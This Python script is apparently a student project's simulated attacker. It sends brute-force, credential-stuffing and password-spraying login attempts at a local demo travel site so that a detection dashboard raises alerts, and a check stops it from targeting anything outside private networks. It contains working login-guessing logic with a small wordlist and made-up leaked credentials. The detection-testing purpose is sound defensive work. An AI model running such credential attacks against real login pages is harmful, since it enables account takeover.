"""
TripNest attacker - simulated attacker for the SentinelAI live demo (CSE 499B)
=============================================================================

Runs on the ATTACKER computer (the PC). It sends login attempts to the
TripNest demo site over Wi-Fi, exactly like a real password-guessing tool.
SentinelAI should then raise alerts on the /live dashboard.

    python attack.py bruteforce
    python attack.py stuffing
    python attack.py spray
    python attack.py demo          (bruteforce, then stuffing, with a pause)

Add --target http://<Mac address>:8080 if the Mac's address is not the
default below. The Mac prints its address when the demo site starts.

Needs only Python 3 (no extra packages). Works on Windows, macOS and Linux.

SAFETY: this script refuses to attack anything that is not on a private
network (192.168.x.x, 10.x.x.x, 172.16-31.x.x or this computer). It cannot be
pointed at a real website on the internet.

WHAT EACH ATTACK LOOKS LIKE TO SENTINELAI (rules from backend/thresholds.py):
  bruteforce : 12 wrong passwords on ONE account, ~0.6 s apart
               -> Brute Force (High 92, MITRE T1110)   needs 5 fails in 60 s
  stuffing   : 6 DIFFERENT accounts, each with a different leaked password
               -> Credential Stuffing (High 85, T1110.004)   needs 5 accounts
  spray      : ONE common password tried on 6 different accounts
               -> Password Spraying (High 82, T1110.003)

IMPORTANT FOR SPRAY: SentinelAI tells spraying from stuffing by looking at ALL
failed logins from one IP in the last 10 minutes. If this PC already ran
bruteforce or stuffing in that time, a spray looks like stuffing too. So run
spray on its own: reset SentinelAI on the Mac first (or wait 10 minutes).
That is why the "demo" mode runs bruteforce + stuffing only.
"""

import argparse
import ipaddress
import socket
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

DEFAULT_TARGET = "http://192.168.68.100:8080"
VICTIM = "rahim@tripnest.demo"

# A tiny "common passwords" list, like the top of a real attacker wordlist.
# The real password is NOT in it, so every attempt fails, as in most attacks.
WORDLIST = ["123456", "password", "12345678", "qwerty", "admin123", "rahim123",
            "iloveyou", "dhaka2026", "welcome1", "abc123", "letmein", "Passw0rd"]

# Pretend leaked list: (email, password) pairs "bought from a data breach".
LEAKED = [("karim.hossain@gmail.com", "karim@1990"),
          ("sumaiya.akter@yahoo.com", "sumi2244"),
          ("tanvir@tripnest.demo", "tanvir#55"),
          ("farhan.rahman@outlook.com", "Farhan!88"),
          ("nusrat@tripnest.demo", "nusrat2023"),
          ("mehedi.hasan@gmail.com", "mehedi_007")]

SPRAY_PASSWORD = "Bangladesh@2026"
SPRAY_ACCOUNTS = ["rahim@tripnest.demo", "nusrat@tripnest.demo", "tanvir@tripnest.demo",
                  "admin@tripnest.demo", "booking@tripnest.demo", "support@tripnest.demo"]


def check_target_is_private(target: str) -> None:
    """Stop unless the target is on a private network or this computer."""
    host = urllib.parse.urlparse(target).hostname
    if not host:
        sys.exit(f"Not a valid address: {target}")
    try:
        ip = ipaddress.ip_address(socket.gethostbyname(host))
    except (socket.gaierror, ValueError):
        sys.exit(f"Cannot find the address {host}. Is the Mac on the same Wi-Fi?")
    if not (ip.is_private or ip.is_loopback):
        sys.exit(f"Refusing: {host} ({ip}) is not on a private network. "
                 "This tool only attacks the TripNest demo site.")


def try_login(target: str, email: str, password: str) -> str:
    """Send one login attempt. Returns 'FAILED', 'SUCCESS' or an error word."""
    body = urllib.parse.urlencode({"email": email, "password": password}).encode()
    request = urllib.request.Request(
        f"{target}/login", data=body, method="POST",
        headers={"Content-Type": "application/x-www-form-urlencoded",
                 "User-Agent": "TripNest-demo-attacker/1.0"},
    )
    try:
        with urllib.request.urlopen(request, timeout=5):
            return "SUCCESS"
    except urllib.error.HTTPError as err:
        return "FAILED" if err.code == 401 else f"HTTP {err.code}"
    except Exception:
        return "NO ANSWER"


def run(target: str, title: str, attempts, delay: float) -> None:
    print(f"\n=== {title} ===")
    for n, (email, password) in enumerate(attempts, 1):
        result = try_login(target, email, password)
        print(f"  [{n:2}] {email:<28} {password:<16} -> {result}")
        if result == "NO ANSWER":
            sys.exit("\nThe site did not answer. Check: is app.py running on the Mac, "
                     "is the address right, are both computers on the same Wi-Fi?")
        time.sleep(delay)
    print("  done - check the SentinelAI /live dashboard")


def bruteforce(target):
    run(target, f"BRUTE FORCE on {VICTIM}",
        [(VICTIM, pw) for pw in WORDLIST], delay=0.6)


def stuffing(target):
    run(target, "CREDENTIAL STUFFING with a leaked list", LEAKED, delay=0.8)


def spray(target):
    print("\nReminder: spray must run alone. Reset SentinelAI on the Mac first "
          "if this PC ran another attack in the last 10 minutes.")
    run(target, f"PASSWORD SPRAYING with '{SPRAY_PASSWORD}'",
        [(acct, SPRAY_PASSWORD) for acct in SPRAY_ACCOUNTS], delay=0.8)


def main():
    parser = argparse.ArgumentParser(description="Simulated attacker for the TripNest demo site.")
    parser.add_argument("attack", choices=["bruteforce", "stuffing", "spray", "demo"])
    parser.add_argument("--target", default=DEFAULT_TARGET,
                        help=f"TripNest site address (default {DEFAULT_TARGET})")
    args = parser.parse_args()
    target = args.target.rstrip("/")

    check_target_is_private(target)
    print(f"Target: {target}  (TripNest demo site)")

    if args.attack == "bruteforce":
        bruteforce(target)
    elif args.attack == "stuffing":
        stuffing(target)
    elif args.attack == "spray":
        spray(target)
    else:
        bruteforce(target)
        print("\n...pausing 8 seconds so the audience can read the first alert...")
        time.sleep(8)
        stuffing(target)


if __name__ == "__main__":
    main()
